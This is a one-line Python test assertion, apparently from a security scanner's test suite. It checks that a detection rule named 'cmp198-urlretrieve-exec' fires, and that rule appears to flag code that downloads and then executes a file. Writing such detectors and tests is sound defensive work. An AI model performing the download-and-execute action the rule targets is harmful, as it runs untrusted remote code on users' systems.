    assert [r for r in out["rules"] if r["rule"] == "cmp198-urlretrieve-exec"], out
